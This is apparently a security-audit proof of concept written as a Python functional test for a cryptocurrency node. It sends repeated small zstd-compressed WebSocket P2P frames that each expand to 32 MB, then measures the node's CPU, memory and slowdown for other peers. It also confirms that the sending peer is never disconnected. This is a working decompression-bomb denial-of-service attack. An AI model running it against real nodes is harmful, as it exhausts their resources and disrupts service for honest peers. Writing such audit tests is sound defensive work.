#!/usr/bin/env python3
"""Audit proof: a compressed P2P WebSocket frame of a few kB expands to the
block payload limit (32 MB) whatever message type it carries, and a
"sealedheader" of that size is dropped without penalty, so the same peer can
repeat it indefinitely.
"""

import struct
import subprocess
import time

import zstandard

from test_framework.p2p import NetworkThread, P2PInterface
from test_framework.test_framework import BitcoinTestFramework
from test_framework.ws_transport import (
    OP_BINARY,
    P2P_ZSTD_DICT_VERSION,
    RSV2,
    p2p_zstd_dict,
)

import os
FRAMES = int(os.environ.get("AUDIT_FRAMES", "100"))
PLAIN = 32_000_000


def cpu_seconds(pid):
    out = subprocess.check_output(["ps", "-o", "time=", "-p", str(pid)]).decode().strip()
    parts = out.split(":")
    secs = float(parts[-1]) + 60 * int(parts[-2])
    if len(parts) > 2:
        secs += 3600 * int(parts[-3])
    return secs


def rss_mb(pid):
    return int(subprocess.check_output(["ps", "-o", "rss=", "-p", str(pid)]).decode()) / 1024


class ZstdExpansion(BitcoinTestFramework):
    def set_test_params(self):
        self.num_nodes = 1
        self.setup_clean_chain = True
        self.extra_args = [
            ["-regtestlaunchissuance", "-coinbaseversion=7", "-gbtwithoutpeers=1"]
        ]

    def run_test(self):
        node = self.nodes[0]
        peer = node.add_p2p_connection(P2PInterface())
        other = node.add_p2p_connection(P2PInterface())
        assert peer.ws is not None and peer.ws.v2 is not None, "expected p2p-v2 WebSocket"

        name = b"sealedheader"
        body = b"\x00" + bytes([len(name)]) + name + bytes(PLAIN)
        zdict = zstandard.ZstdCompressionDict(
            p2p_zstd_dict(), dict_type=zstandard.DICT_TYPE_RAWCONTENT
        )
        params = zstandard.ZstdCompressionParameters.from_level(3, window_log=20, write_content_size=True)
        frame = zstandard.ZstdCompressor(
            dict_data=zdict, compression_params=params
        ).compress(body)
        wire = b"\x01" + struct.pack("<I", P2P_ZSTD_DICT_VERSION) + frame
        self.log.info(f"one frame: {len(wire)} bytes on the wire -> {len(body)} bytes plain")

        pid = node.process.pid
        cpu0, rss0 = cpu_seconds(pid), rss_mb(pid)
        start = time.time()

        def write():
            for _ in range(FRAMES):
                peer._transport.write(peer.ws._frame(OP_BINARY, wire, rsv=RSV2))

        NetworkThread.network_event_loop.call_soon_threadsafe(write)
        time.sleep(0.2)
        t_other = time.time()
        other.sync_with_ping(timeout=300)
        t_other = time.time() - t_other
        peer.sync_with_ping(timeout=300)
        elapsed = time.time() - start
        cpu1, rss1 = cpu_seconds(pid), rss_mb(pid)

        info = [p for p in node.getpeerinfo()]
        self.log.info(
            f"{FRAMES} frames, {FRAMES * len(wire)} bytes sent in total: node CPU "
            f"+{cpu1 - cpu0:.2f}s, wall {elapsed:.2f}s, RSS {rss0:.0f} -> {rss1:.0f} MB; "
            f"another peer's ping took {t_other:.2f}s; sender still connected: "
            f"{peer.is_connected}; peers={len(info)}"
        )
        self.log.info(
            f"amplification: {1e6 * (cpu1 - cpu0) / (FRAMES * len(wire)):.1f} us of node CPU per byte sent; "
            f"{FRAMES * PLAIN / (FRAMES * len(wire)):.0f}x bytes expanded"
        )
        assert peer.is_connected
        assert len(wire) < 20_000


if __name__ == "__main__":
    ZstdExpansion().main()
